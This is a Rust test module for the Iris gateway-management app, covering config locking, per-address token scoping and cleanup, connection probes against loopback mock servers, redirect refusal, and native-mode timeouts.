        assert_eq!(std::fs::read_to_string(&path).unwrap(), untouched);
        apply_and_save(&path, &lock, |cfg| {
            cfg.ui.density = "compact".to_string();
            Ok(())
        })
        .unwrap();
        assert_ne!(std::fs::read_to_string(&path).unwrap(), untouched);
    }

    #[test]
    fn a_checked_host_edit_is_compared_and_saved_under_one_lock() {
        let dir = tempdir().expect("tempdir");
        let path = dir.path().join("config.json");
        let mut initial = two_host_config();
        initial.hosts[0].gateway_restart_command = Some("restart-demo".to_string());
        save_config(&path, &initial).unwrap();
        let state = AppState::load_headless(Some(path.clone())).unwrap();
        let host_id = initial.hosts[0].id.clone();
        let edit = |input: &HostInput| {
            update_host_checked(&state, &host_id, input, |stored| {
                assert!(
                    state.config.try_read().is_err(),
                    "the check runs under the lock the edit is saved under"
                );
                if keeps_computer_only_host_settings(stored, input) { Ok(()) } else { Err("refused") }
            })
        };

        // The restart command came back as saved, so the rest of the edit goes through.
        let mut input = host_input("Renamed", &initial.hosts[0].base_url);
        input.gateway_restart_command = Some("restart-demo".to_string());
        edit(&input).unwrap().unwrap();
        assert_eq!(state.config.read().unwrap().hosts[0].name, "Renamed");

        // The command is cleared on the computer: the same edit, now out of date, must not
        // bring it back.
        apply_and_save(&path, &state.config, |cfg| {
            cfg.hosts[0].gateway_restart_command = None;
            Ok(())
        })
        .unwrap();
        assert_eq!(edit(&input).unwrap_err(), "refused");
        assert_eq!(load_or_init_config(&path).unwrap().hosts[0].gateway_restart_command, None);
    }

    #[test]
    fn local_profiles_are_listed_from_the_hermes_home() {
        let dir = tempdir().expect("tempdir");
        assert!(local_profile_names(dir.path()).is_empty());

        let profiles = dir.path().join("profiles");
        std::fs::create_dir_all(profiles.join("worker")).unwrap();
        std::fs::create_dir_all(profiles.join("Alpha")).unwrap();
        std::fs::create_dir_all(profiles.join(".cache")).unwrap();
        std::fs::write(profiles.join("notes.txt"), "not a profile").unwrap();
        assert_eq!(local_profile_names(dir.path()), vec!["Alpha", "worker"]);

        let mut host = IrisConfig::default().hosts.remove(0);
        host.hermes_home = Some(dir.path().display().to_string());
        let found = profile_suggestions(&host);
        assert_eq!(found.source, "local");
        assert_eq!(found.profiles, vec!["Alpha", "worker"]);

        // A remote host without a Hermes home has nothing to list.
        host.hermes_home = None;
        host.base_url = "https://gateway.example.test:8642".to_string();
        let remote = profile_suggestions(&host);
        assert_eq!(remote.source, "none");
        assert!(remote.profiles.is_empty());
    }

    /// Minimal gateway double. `token` is the accepted bearer token; `detailed` selects how
    /// `/health/detailed` behaves.
    async fn spawn_gateway(token: &'static str, detailed: &'static str) -> String {
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("addr");
        tokio::spawn(async move {
            loop {
                let Ok((mut socket, _)) = listener.accept().await else {
                    break;
                };
                tokio::spawn(async move {
                    let mut buf = vec![0u8; 4096];
                    let n = socket.read(&mut buf).await.unwrap_or(0);
                    let request = String::from_utf8_lossy(&buf[..n]).to_string();
                    let path = request.split_whitespace().nth(1).unwrap_or("").to_string();
                    let authed = request
                        .to_lowercase()
                        .contains(&format!("authorization: bearer {token}"));
                    let (code, body) = if path == "/health" {
                        if detailed == "not_gateway" {
                            ("200 OK", "<html>hello</html>".to_string())
                        } else {
                            ("200 OK", r#"{"status":"ok","version":"1.2.3"}"#.to_string())
                        }
                    } else if path == "/health/detailed" {
                        match detailed {
                            "absent" => ("404 Not Found", "{}".to_string()),
                            "open" => ("200 OK", r#"{"status":"ok","version":"1.2.4"}"#.to_string()),
                            _ if !authed => ("401 Unauthorized", r#"{"error":"bad key"}"#.to_string()),
                            "degraded" => ("200 OK", r#"{"status":"degraded"}"#.to_string()),
                            _ => ("200 OK", r#"{"status":"ok","version":"1.2.4"}"#.to_string()),
                        }
                    } else if path.starts_with("/api/sessions") {
                        if authed {
                            ("200 OK", r#"{"sessions":[]}"#.to_string())
                        } else {
                            ("401 Unauthorized", "{}".to_string())
                        }
                    } else {
                        ("404 Not Found", "{}".to_string())
                    };
                    let response = format!(
                        "HTTP/1.1 {code}\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = socket.write_all(response.as_bytes()).await;
                    let _ = socket.shutdown().await;
                });
            }
        });
        format!("http://{addr}")
    }

    #[tokio::test]
    async fn connection_test_reports_healthy_rejected_and_required() {
        let base = spawn_gateway("good-token", "auth").await;
        let client = probe_client();

        let healthy = probe_connection(&client, &base, Some("good-token")).await;
        assert_eq!(healthy.outcome, ConnectionOutcome::Healthy);
        assert!(healthy.token_checked);
        assert_eq!(healthy.version.as_deref(), Some("1.2.4"));
        assert!(healthy.latency_ms.is_some());

        let rejected = probe_connection(&client, &base, Some("wrong-token")).await;
        assert_eq!(rejected.outcome, ConnectionOutcome::TokenRejected);
        assert_eq!(rejected.version.as_deref(), Some("1.2.3"));

        let required = probe_connection(&client, &base, None).await;
        assert_eq!(required.outcome, ConnectionOutcome::TokenRequired);
        let blank = probe_connection(&client, &base, Some("   ")).await;
        assert_eq!(blank.outcome, ConnectionOutcome::TokenRequired);
    }

    #[tokio::test]
    async fn connection_test_reports_unreachable_and_invalid_addresses() {
        let client = probe_client();
        // Bind and drop a listener to get a port with nothing listening on it.
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("addr");
        drop(listener);

        let unreachable = probe_connection(&client, &format!("http://{addr}"), Some("t")).await;
        assert_eq!(unreachable.outcome, ConnectionOutcome::Unreachable);
        assert!(unreachable.latency_ms.is_none());

        let invalid = probe_connection(&client, "gateway.example.test", None).await;
        assert_eq!(invalid.outcome, ConnectionOutcome::InvalidUrl);
    }

    #[tokio::test]
    async fn connection_test_handles_other_gateway_shapes() {
        let client = probe_client();

        let not_gateway = spawn_gateway("good-token", "not_gateway").await;
        let result = probe_connection(&client, &not_gateway, Some("good-token")).await;
        assert_eq!(result.outcome, ConnectionOutcome::NotAGateway);

        let degraded = spawn_gateway("good-token", "degraded").await;
        let result = probe_connection(&client, &degraded, Some("good-token")).await;
        assert_eq!(result.outcome, ConnectionOutcome::Degraded);
        assert_eq!(result.status.as_deref(), Some("degraded"));

        let open = spawn_gateway("good-token", "open").await;
        let result = probe_connection(&client, &open, None).await;
        assert_eq!(result.outcome, ConnectionOutcome::Healthy);
        assert!(!result.token_checked);

        // Gateway without /health/detailed: the token is checked through the session list.
        let old = spawn_gateway("good-token", "absent").await;
        let accepted = probe_connection(&client, &old, Some("good-token")).await;
        assert_eq!(accepted.outcome, ConnectionOutcome::Healthy);
        assert!(accepted.token_checked);
        let rejected = probe_connection(&client, &old, Some("wrong-token")).await;
        assert_eq!(rejected.outcome, ConnectionOutcome::TokenRejected);
        let unchecked = probe_connection(&client, &old, None).await;
        assert_eq!(unchecked.outcome, ConnectionOutcome::Healthy);
        assert!(!unchecked.token_checked);
    }

    #[test]
    fn a_token_reference_names_one_address_in_all_its_spellings() {
        let reference = |url: &str| host_secret_ref("host-a", url);
        assert_eq!(reference("https://gw.example.test"), "iris:host:host-a@https://gw.example.test");
        for same in ["https://GW.example.test/", "https://gw.example.test:443", " https://gw.example.test// "] {
            assert_eq!(reference(same), reference("https://gw.example.test"), "{same}");
        }
        for other in [
            "http://gw.example.test",
            "https://gw.example.test:8443",
            "https://gw.example.test.other.test",
            "https://gw.example.test/hermes",
            "https://other.example.test",
        ] {
            assert_ne!(reference(other), reference("https://gw.example.test"), "{other}");
        }
        assert!(validate_base_url(&format!("https://{}.test", "a".repeat(500))).is_err());
    }

    /// Iris with one host that has a token, and the config file it was started from.
    fn state_with_token(dir: &tempfile::TempDir, base_url: &str, secret_ref: &str) -> AppState {
        let config = serde_json::json!({
            "version": 1,
            "hosts": [{
                "id": "host-remote", "name": "Remote", "baseUrl": base_url,
                "secretRef": secret_ref, "sessionConnection": "api"
            }],
            "agents": [{ "id": "agent-alpha", "hostId": "host-remote", "name": "Alpha", "color": "#6366f1" }],
            "projects": []
        });
        std::fs::write(dir.path().join("config.json"), config.to_string()).unwrap();
        let state = AppState::load_headless(Some(dir.path().join("config.json"))).unwrap();
        if env_var_of(secret_ref).is_none() {
            state.gateway.secret_store().set_secret(secret_ref, "good-token").unwrap();
        }
        state
    }

    #[tokio::test]
    async fn a_host_moved_to_another_address_leaves_its_token_behind() {
        // Both accept the token, so one that is still sent would be noticed.
        let home = spawn_gateway("good-token", "auth").await;
        let elsewhere = spawn_gateway("good-token", "auth").await;
        // The commands of the desktop app and of a browser save an edit by different names.
        type Save = fn(&AppState, &str, &HostInput) -> Result<WorkspaceSnapshot, SettingsError>;
        let from_a_browser: Save = |state, id, input| update_host_checked(state, id, input, |_| Ok::<(), ()>(())).unwrap();
        for (reference, save) in [
            ("iris:host:host-remote".to_string(), save_host_edit as Save),
            (host_secret_ref("host-remote", &home), save_host_edit),
            (host_secret_ref("host-remote", &home), from_a_browser),
        ] {
            let dir = tempdir().unwrap();
            let state = state_with_token(&dir, &home, &reference);
            let secrets = state.gateway.secret_store().clone();

            // Everything but the address may change.
            let snapshot = save(&state, "host-remote", &host_input("Renamed", &format!("{home}/"))).unwrap();
            assert!(snapshot.hosts[0].token_set);
            assert_eq!(state.gateway.host_health(&current_config(&state).unwrap(), "host-remote").await.status, "ok");

            let snapshot = save(&state, "host-remote", &host_input("Renamed", &elsewhere)).unwrap();
            assert!(!snapshot.hosts[0].token_set);
            assert_eq!(secrets.get_secret(&reference).unwrap(), None, "the old token is deleted");
            let cfg = current_config(&state).unwrap();
            assert!(!state.gateway.host_health(&cfg, "host-remote").await.has_secret);
            let refused = state.gateway.list_skills(&cfg, "agent-alpha").await.unwrap_err();
            assert!(refused.to_string().contains("missing bearer token"), "{refused}");

            // Another credential store may still hold the old entry; it stays out of reach.
            secrets.set_secret(&reference, "good-token").unwrap();
            let refused = state.gateway.list_skills(&cfg, "agent-alpha").await.unwrap_err();
            assert!(refused.to_string().contains("missing bearer token"), "{refused}");

            store_host_token(secrets.as_ref(), &cfg.hosts[0], "new-token").unwrap();
            assert!(build_snapshot(&cfg, secrets.as_ref()).hosts[0].token_set);
        }
    }

    #[test]
    fn a_host_moved_to_another_address_leaves_its_environment_token_behind() {
        let dir = tempdir().unwrap();
        let state = state_with_token(&dir, "https://gw.example.test", "env:IRIS_TEST_MOVED_HOST_TOKEN");
        save_host_edit(&state, "host-remote", &host_input("Renamed", "https://gw.example.test")).unwrap();
        assert_eq!(current_config(&state).unwrap().hosts[0].secret_ref, "env:IRIS_TEST_MOVED_HOST_TOKEN");
        save_host_edit(&state, "host-remote", &host_input("Renamed", "https://other.example.test")).unwrap();
        assert_eq!(
            current_config(&state).unwrap().hosts[0].secret_ref,
            "iris:host:host-remote@https://other.example.test"
        );
    }

    #[test]
    fn a_host_moved_in_the_config_file_leaves_its_token_behind_as_well() {
        let dir = tempdir().unwrap();
        let reference = |url: &str| host_secret_ref("host-remote", url);
        let saved = reference("https://gw.example.test");
        let state = state_with_token(&dir, "https://GW.example.test:443/", &saved);
        assert_eq!(current_config(&state).unwrap().hosts[0].secret_ref, saved, "another spelling");
        let state = state_with_token(&dir, "https://other.example.test", &saved);
        assert_eq!(
            current_config(&state).unwrap().hosts[0].secret_ref,
            reference("https://other.example.test")
        );
        let state = state_with_token(&dir, "https://other.example.test", "iris:host:host-remote");
        assert_eq!(current_config(&state).unwrap().hosts[0].secret_ref, "iris:host:host-remote");

        // Edited while Iris runs: the next saved setting takes the file as it is then.
        let state = state_with_token(&dir, "https://gw.example.test", &saved);
        let path = dir.path().join("config.json");
        let edited = std::fs::read_to_string(&path).unwrap().replace("\"https://gw.example.test\"", "\"https://other.example.test\"");
        std::fs::write(&path, edited).unwrap();
        apply_and_save(&path, &state.config, |_| Ok(())).unwrap();
        let host = current_config(&state).unwrap().hosts.remove(0);
        assert_eq!(host.base_url, "https://other.example.test");
        assert_eq!(host.secret_ref, reference("https://other.example.test"));
    }

    #[test]
    fn a_token_typed_for_an_address_the_host_no_longer_has_is_refused() {
        let mut cfg = IrisConfig::default();
        create_host(&mut cfg, &host_input("Remote", "https://gw.example.test")).unwrap();
        let host = cfg.hosts.last().unwrap();
        for same in [None, Some("https://GW.example.test/")] {
            assert!(require_address(host, same).is_ok(), "{same:?}");
        }
        let refused = require_address(host, Some("https://other.example.test")).unwrap_err();
        assert_eq!(field_of(&refused), ["token"]);
    }

    #[tokio::test]
    async fn a_connection_test_sends_the_saved_token_to_the_saved_address_only() {
        let home = spawn_gateway("good-token", "auth").await;
        let elsewhere = spawn_gateway("good-token", "auth").await;
        let mut cfg = IrisConfig::default();
        let id = create_host(&mut cfg, &host_input("Remote", &home)).unwrap();
        let secrets = MemorySecretStore::new().with_secret(host_secret_ref(&id, &home), "good-token");
        let client = probe_client();
        let test = |url: String, token: Option<&'static str>, host: Option<String>| {
            let (client, secrets, cfg) = (&client, &secrets, &cfg);
            async move { test_connection(client, secrets, cfg, &url, token, host.as_deref()).await }
        };

        let saved = test(format!("{home}/"), None, Some(id.clone())).await;
        assert_eq!(saved.outcome, ConnectionOutcome::Healthy);
        assert!(saved.token_checked);

        let moved = test(elsewhere.clone(), Some("  "), Some(id.clone())).await;
        assert_eq!(moved.outcome, ConnectionOutcome::TokenRequired);
        assert!(moved.message.contains("was not sent"), "{}", moved.message);

        let typed = test(elsewhere.clone(), Some("good-token"), Some(id)).await;
        assert_eq!(typed.outcome, ConnectionOutcome::Healthy);
        let unknown = test(home, None, None).await;
        assert_eq!(unknown.outcome, ConnectionOutcome::TokenRequired);
        assert!(!unknown.message.contains("was not sent"), "{}", unknown.message);
    }

    #[tokio::test]
    async fn connection_test_does_not_follow_a_redirect() {
        let healthy = spawn_gateway("good-token", "auth").await;
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let base = format!("http://{}", listener.local_addr().expect("addr"));
        tokio::spawn(async move {
            while let Ok((mut socket, _)) = listener.accept().await {
                let mut buf = vec![0u8; 4096];
                let _ = socket.read(&mut buf).await;
                let answer = format!(
                    "HTTP/1.1 302 Found\r\nlocation: {healthy}/health\r\ncontent-length: 0\r\nconnection: close\r\n\r\n"
                );
                let _ = socket.write_all(answer.as_bytes()).await;
            }
        });

        let result = probe_connection(&probe_client(), &base, Some("good-token")).await;
        assert_eq!(result.outcome, ConnectionOutcome::NotAGateway);
        assert!(result.message.contains("HTTP 302"), "{}", result.message);
    }

    struct FakeNativeProber {
        probe: Result<Option<(PathBuf, String, Option<i32>)>, String>,
        attach: Result<String, String>,
        handshake: Result<NativeTicketHandshake, String>,
    }

    impl NativeConnectionProber for FakeNativeProber {
        fn probe_tickets(
            &self,
            _hermes_home: Option<&str>,
        ) -> Result<Option<(PathBuf, String, Option<i32>)>, String> {
            self.probe.clone()
        }

        fn attach_readonly(
            &self,
            _bin: &Path,
            _hermes_home: Option<&str>,
        ) -> Result<String, String> {
            self.attach.clone()
        }

        fn verify_ticket_handshake(
            &self,
            _bin: &Path,
            _hermes_home: Option<&str>,
            _expected_instance_id: &str,
        ) -> Result<NativeTicketHandshake, String> {
            self.handshake.clone()
        }
    }

    async fn spawn_native_status_server(expected_ticket: &'static str, body: &'static str) -> String {
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind native");
        let addr = listener.local_addr().expect("addr");
        tokio::spawn(async move {
            while let Ok((mut socket, _)) = listener.accept().await {
                let mut buf = vec![0u8; 4096];
                let n = socket.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).to_string();
                let authed = req
                    .to_lowercase()
                    .contains(&format!("authorization: bearer {expected_ticket}"));
                let (code, payload) = if authed && req.starts_with("GET /api/status ") {
                    ("200 OK", body)
                } else {
                    ("401 Unauthorized", r#"{"error":"bad ticket"}"#)
                };
                let resp = format!(
                    "HTTP/1.1 {code}\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{payload}",
                    payload.len()
                );
                let _ = socket.write_all(resp.as_bytes()).await;
                let _ = socket.shutdown().await;
            }
        });
        format!("http://{addr}")
    }

    #[tokio::test]
    async fn native_connection_test_never_hits_http_8642_and_handles_all_outcomes() {
        use std::sync::atomic::{AtomicUsize, Ordering};
        use std::sync::Arc;

        // Canary listener playing the role of HTTP :8642. Native mode must NEVER touch it.
        let canary_hits = Arc::new(AtomicUsize::new(0));
        let canary_hits_srv = Arc::clone(&canary_hits);
        let canary = TcpListener::bind("127.0.0.1:0").await.expect("bind canary");
        let canary_url = format!("http://{}", canary.local_addr().unwrap());
        tokio::spawn(async move {
            while let Ok((mut socket, _)) = canary.accept().await {
                canary_hits_srv.fetch_add(1, Ordering::SeqCst);
                let mut buf = vec![0u8; 4096];
                let _ = socket.read(&mut buf).await;
                let body = r#"{"status":"ok","version":"0.8.0"}"#;
                let resp = format!(
                    "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = socket.write_all(resp.as_bytes()).await;
                let _ = socket.shutdown().await;
            }
        });

        let client = probe_client();
        let secrets = MemorySecretStore::new();
        let cfg = IrisConfig::default();
        let supported_probe =
            r#"{"protocol":1,"purposes":["native-http","interactive"],"windows_service_session":false}"#
                .to_string();

        // 1. Missing Hermes CLI -> hermes_not_found
        let missing = test_host_connection_with(
            &client,
            &secrets,
            &cfg,
            &canary_url,
            None,
            None,
            Some("auto"),
            None,
            Arc::new(FakeNativeProber {
                probe: Ok(None),
                attach: Ok(String::new()),
                handshake: Err("unused".into()),
            }),
        )
        .await;
        assert_eq!(missing.outcome, ConnectionOutcome::HermesNotFound);
        assert_eq!(missing.transport_mode, "native");
        assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

        // 2. Non-existent explicit Hermes home -> hermes_not_found
        let dir = tempdir().unwrap();
        let absent_home = dir.path().join("no-such-hermes");
        let bad_home = test_host_connection_with(
            &client,
            &secrets,
            &cfg,
            &canary_url,
            None,
            None,
            Some("auto"),
            Some(absent_home.to_str().unwrap()),
            Arc::new(FakeNativeProber {
                probe: Ok(Some((PathBuf::from("hermes"), supported_probe.clone(), Some(0)))),
                attach: Ok(String::new()),
                handshake: Err("unused".into()),
            }),
        )
        .await;
        assert_eq!(bad_home.outcome, ConnectionOutcome::HermesNotFound);
        assert_eq!(bad_home.transport_mode, "native");
        assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

        // 3. Older Hermes without native tickets -> native_unsupported_use_http
        let unsupported = test_host_connection_with(
            &client,
            &secrets,
            &cfg,
            &canary_url,
            None,
            None,
            Some("auto"),
            None,
            Arc::new(FakeNativeProber {
                probe: Ok(Some((PathBuf::from("hermes"), String::new(), Some(2)))),
                attach: Ok(String::new()),
                handshake: Err("unused".into()),
            }),
        )
        .await;
        assert_eq!(unsupported.outcome, ConnectionOutcome::NativeUnsupportedUseHttp);
        assert!(unsupported.message.contains("HTTP API"), "{}", unsupported.message);
        assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

        // 4. Stopped local gateway -> gateway_not_running
        let stopped = test_host_connection_with(
            &client,
            &secrets,
            &cfg,
            &canary_url,
            None,
            None,
            Some("auto"),
            None,
            Arc::new(FakeNativeProber {
                probe: Ok(Some((PathBuf::from("hermes"), supported_probe.clone(), Some(0)))),
                attach: Ok(r#"{"state":"absent","reason_code":"not_running"}"#.to_string()),
                handshake: Err("unused".into()),
            }),
        )
        .await;
        assert_eq!(stopped.outcome, ConnectionOutcome::GatewayNotRunning);
        assert_eq!(stopped.transport_mode, "native");
        assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

        // 5. Gateway refused -> refused
        let refused = test_host_connection_with(
            &client,
            &secrets,
            &cfg,
            &canary_url,
            None,
            None,
            Some("auto"),
            None,
            Arc::new(FakeNativeProber {
                probe: Ok(Some((PathBuf::from("hermes"), supported_probe.clone(), Some(0)))),
                attach: Ok(r#"{"state":"draining","reason_code":"update_paused","detail":"Paused"}"#.to_string()),
                handshake: Err("unused".into()),
            }),
        )
        .await;
        assert_eq!(refused.outcome, ConnectionOutcome::Refused);
        assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

        // 6. Healthy Native gateway -> native_ready via native api_origin, 0 hits on canary :8642
        let native_origin = spawn_native_status_server(
            "demo-ticket-123",
            r#"{"gateway_running":true,"overall":"ok","version":"0.9.5"}"#,
        )
        .await;
        let attach_ready = serde_json::json!({
            "state": "ready",
            "endpoint": {
                "api_origin": native_origin,
                "profile_id": "default",
                "instance_id": "inst-1",
                "runtime_protocol": 1,
                "capabilities": ["session-authority-v1"]
            }
        })
        .to_string();
        let ready = test_host_connection_with(
            &client,
            &secrets,
            &cfg,
            &canary_url,
            None,
            None,
            Some("auto"),
            None,
            Arc::new(FakeNativeProber {
                probe: Ok(Some((PathBuf::from("hermes"), supported_probe, Some(0)))),
                attach: Ok(attach_ready),
                handshake: Ok(NativeTicketHandshake::Ready {
                    api_origin: native_origin,
                    ticket: "demo-ticket-123".to_string(),
                }),
            }),
        )
        .await;
        assert_eq!(ready.outcome, ConnectionOutcome::NativeReady);
        assert_eq!(ready.transport_mode, "native");
        assert_eq!(ready.version.as_deref(), Some("0.9.5"));
        assert!(!ready.token_checked);
        assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

        // 7. Explicit HTTP API mode on the same loopback URL DOES test HTTP :8642.
        let http_res = test_host_connection_with(
            &client,
            &secrets,
            &cfg,
            &canary_url,
            None,
            None,
            Some("api"),
            None,
            Arc::new(FakeNativeProber {
                probe: Err("should not run native probe in api mode".into()),
                attach: Err("unused".into()),
                handshake: Err("unused".into()),
            }),
        )
        .await;
        assert_eq!(http_res.outcome, ConnectionOutcome::Healthy);
        assert_eq!(http_res.transport_mode, "http");
        assert!(canary_hits.load(Ordering::SeqCst) >= 1);
    }

    #[test]
    fn extract_gateway_profiles_parses_shapes_and_filters_default_and_hidden() {
        let payload = serde_json::json!({
            "profiles": ["research", "default", ".hidden", "Writing", "bad/name"],
            "served_profiles": [
                {"name": "ops"},
                {"profile": "research"},
                {"id": "root"}
            ],
            "bridge": {
                "profiles": {"builder": {}, ".deleted": {}}
            }
        });
        assert_eq!(
            extract_gateway_profiles(&payload),
            vec!["builder", "ops", "research", "Writing"]
        );
    }

    #[tokio::test]
    async fn native_connection_probe_times_out_cleanly_on_hung_cli() {
        struct HangingProber {
            hang_step: &'static str,
        }
        impl NativeConnectionProber for HangingProber {
            fn probe_tickets(
                &self,
                _hermes_home: Option<&str>,
            ) -> Result<Option<(PathBuf, String, Option<i32>)>, String> {
                if self.hang_step == "probe" {
                    std::thread::sleep(Duration::from_millis(400));
                }
                Ok(Some((
                    PathBuf::from("hermes"),
                    r#"{"supported":true,"protocol":1,"purposes":["native-http","interactive"],"windows_service_session":false}"#
                        .to_string(),
                    Some(0),
                )))
            }
            fn attach_readonly(&self, _bin: &Path, _hermes_home: Option<&str>) -> Result<String, String> {
                if self.hang_step == "attach" {
                    std::thread::sleep(Duration::from_millis(400));
                }
                Ok(serde_json::json!({
                    "state": "ready",
                    "endpoint": {
                        "api_origin": "http://127.0.0.1:9999",
                        "profile_id": "default",
                        "instance_id": "inst-1",
                        "runtime_protocol": 1,
                        "capabilities": ["session-authority-v1"]
                    }
                })
                .to_string())
            }
            fn verify_ticket_handshake(
                &self,
                _bin: &Path,
                _hermes_home: Option<&str>,
                _expected_instance_id: &str,
            ) -> Result<NativeTicketHandshake, String> {
                if self.hang_step == "handshake" {
                    std::thread::sleep(Duration::from_millis(400));
                }
                Ok(NativeTicketHandshake::Refused("unreachable".into()))
            }
        }

        let client = probe_client();
        let short = Duration::from_millis(40);
        for step in ["probe", "attach", "handshake"] {
            let started = Instant::now();
            let res = probe_native_connection_with_timeouts(
                &client,
                None,
                std::sync::Arc::new(HangingProber { hang_step: step }),
                short,
                short,
                short,
            )
            .await;
            assert!(
                started.elapsed() < Duration::from_millis(350),
                "step {step} should time out promptly"
            );
            assert_eq!(res.outcome, ConnectionOutcome::Refused, "step {step}");
            assert_eq!(res.transport_mode, "native", "step {step}");
            assert!(
                res.message.contains("Hermes did not answer in time"),
                "step {step} message: {}",
                res.message
            );
        }
    }
}
